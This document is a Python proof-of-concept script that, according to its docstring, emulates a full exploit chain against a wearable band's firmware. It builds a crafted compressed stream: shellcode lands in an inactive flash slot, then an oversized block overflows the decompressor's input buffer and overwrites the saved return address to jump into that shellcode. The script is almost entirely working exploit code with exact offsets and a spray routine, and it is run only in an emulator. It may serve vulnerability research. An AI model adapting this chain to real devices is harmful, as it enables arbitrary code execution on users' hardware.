#!/usr/bin/env python3
"""Full offline chain: `0x82` decompressor -> slot write -> stack hijack -> shellcode.

Two staging blocks are fed to `0x54d40`:

  block 1  stored block, writes 0x1000 bytes (shellcode first) to slot+0
  block 2  total length 0x77600, overflows the 0x1400 input buffer up to the
           task stack and replaces the saved return address with slot+1

The slot is emulated as memory at its QSPI address, and the write path is
stubbed so the bytes land there.  If the shellcode runs, it leaves two markers
in SRAM.  Nothing talks to the band.

Usage:
    python3 poc_chain.py [payload.bin] [shellcode.bin]
"""

from __future__ import annotations

import struct
import sys

from unicorn import UC_HOOK_CODE
from unicorn.arm_const import (
    UC_ARM_REG_LR,
    UC_ARM_REG_PC,
    UC_ARM_REG_R0,
    UC_ARM_REG_R1,
    UC_ARM_REG_R2,
    UC_ARM_REG_R3,
    UC_ARM_REG_SP,
)

sys.path.insert(0, "../2026-11-29-offline-emulation")
from probe import Machine, SRAM_TOP  # noqa: E402

SLOT = 0x1640_0000          # inactive slot B in the QSPI window
SLOT_SIZE = 0x2_0000
OUT_LEN = 0x1000            # decompressor output block size
OVERFLOW_LEN = 0x77600      # reaches the saved lr at buffer + 0x7750c
MARKER_A = 0x2000_0100
MARKER_B = 0x2000_0104


def stored_block(payload: bytes) -> bytes:
    """9-byte header + payload; header: flags, total, out_len."""
    total = 9 + len(payload)
    return b"\x02" + struct.pack("<II", total, len(payload)) + payload


def build_stream(shellcode: bytes) -> tuple[bytes, int]:
    if len(shellcode) > OUT_LEN:
        raise ValueError("shellcode does not fit in one output block")
    first = bytearray(OUT_LEN)
    first[:len(shellcode)] = shellcode
    block1 = stored_block(bytes(first))

    second = bytearray(OVERFLOW_LEN)
    # The saved lr sits at buffer + 0x7750c, i.e. on a 4-byte boundary.
    # Spray from offset 0 so that slot receives a whole word, then write the
    # real header over the first nine bytes.
    for off in range(0, OVERFLOW_LEN - 3, 4):
        struct.pack_into("<I", second, off, SLOT | 1)
    struct.pack_into("<BII", second, 0, 0x02, OVERFLOW_LEN, OUT_LEN)
    return block1 + bytes(second), len(block1)


def main(argv: list[str]) -> int:
    payload_path = argv[1] if len(argv) > 1 else "/tmp/opencode/payload.bin"
    shell_path = argv[2] if len(argv) > 2 else "shellcode.bin"
    payload = open(payload_path, "rb").read()
    shellcode = open(shell_path, "rb").read()

    stream, block2_off = build_stream(shellcode)
    m = Machine(payload)
    uc = m.uc
    uc.mem_map(SLOT, SLOT_SIZE)
    uc.mem_write(SLOT, bytes(SLOT_SIZE))

    writes: list[tuple[int, int]] = []
    reads: list[tuple[int, int]] = []

    def hook(uc, address, _size, _user):
        if address in (0xDE098, 0xDF258):
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))
        elif address == 0xE7ABC:
            off = uc.reg_read(UC_ARM_REG_R1)
            buf = uc.reg_read(UC_ARM_REG_R2)
            length = uc.reg_read(UC_ARM_REG_R3)
            chunk = stream[off:off + length]
            chunk += bytes(length - len(chunk))
            uc.mem_write(buf, chunk)
            reads.append((off, length))
            uc.reg_write(UC_ARM_REG_R0, length)
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))
        elif address == 0x52628:
            off = uc.reg_read(UC_ARM_REG_R1)
            buf = uc.reg_read(UC_ARM_REG_R2)
            length = uc.reg_read(UC_ARM_REG_R3)
            if off + length <= SLOT_SIZE:
                uc.mem_write(SLOT + off, bytes(uc.mem_read(buf, length)))
                writes.append((off, length))
            uc.reg_write(UC_ARM_REG_R0, 1)
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))

    uc.hook_add(UC_HOOK_CODE, hook)

    sp = SRAM_TOP - 0x20
    uc.reg_write(UC_ARM_REG_SP, sp)
    for off in (0, 4, 0x58, 0x5C):
        uc.mem_write(sp + off, bytes(4))
    uc.reg_write(UC_ARM_REG_R0, 0x1111)      # handle
    uc.reg_write(UC_ARM_REG_R1, 0)           # staging offset base
    uc.reg_write(UC_ARM_REG_R2, len(stream))  # staging size
    uc.reg_write(UC_ARM_REG_R3, 0x2222)      # resource device
    uc.reg_write(UC_ARM_REG_LR, 0x0FF0_0001)

    error = None
    try:
        uc.emu_start(0x54D40 | 1, 0, count=20_000_000)
    except Exception as exc:  # noqa: BLE001
        error = exc

    a = struct.unpack("<I", bytes(uc.mem_read(MARKER_A, 4)))[0]
    b = struct.unpack("<I", bytes(uc.mem_read(MARKER_B, 4)))[0]
    slot0 = bytes(uc.mem_read(SLOT, 16))

    print(f"stream: {len(stream)} bytes, block 2 at 0x{block2_off:x}")
    print(f"reads: {[(hex(o), hex(n)) for o, n in reads]}")
    print(f"slot writes: {[(hex(o), hex(n)) for o, n in writes]}")
    print(f"slot[:16] = {slot0.hex()}")
    print(f"shellcode  = {shellcode[:16].hex()}")
    print(f"final pc   = 0x{uc.reg_read(UC_ARM_REG_PC):08x}"
          + (f" ({error})" if error else ""))
    print(f"marker 0x{MARKER_A:08x} = 0x{a:08x}")
    print(f"marker 0x{MARKER_B:08x} = 0x{b:08x}")

    wrote_ok = any(o == 0 and n == OUT_LEN for o, n in writes)
    hijacked = uc.reg_read(UC_ARM_REG_PC) != 0x0FF0_0000
    ok = wrote_ok and a == 0xDEADBEEF and b == 0x42
    print("chain:", "PASS" if ok else "FAIL")
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
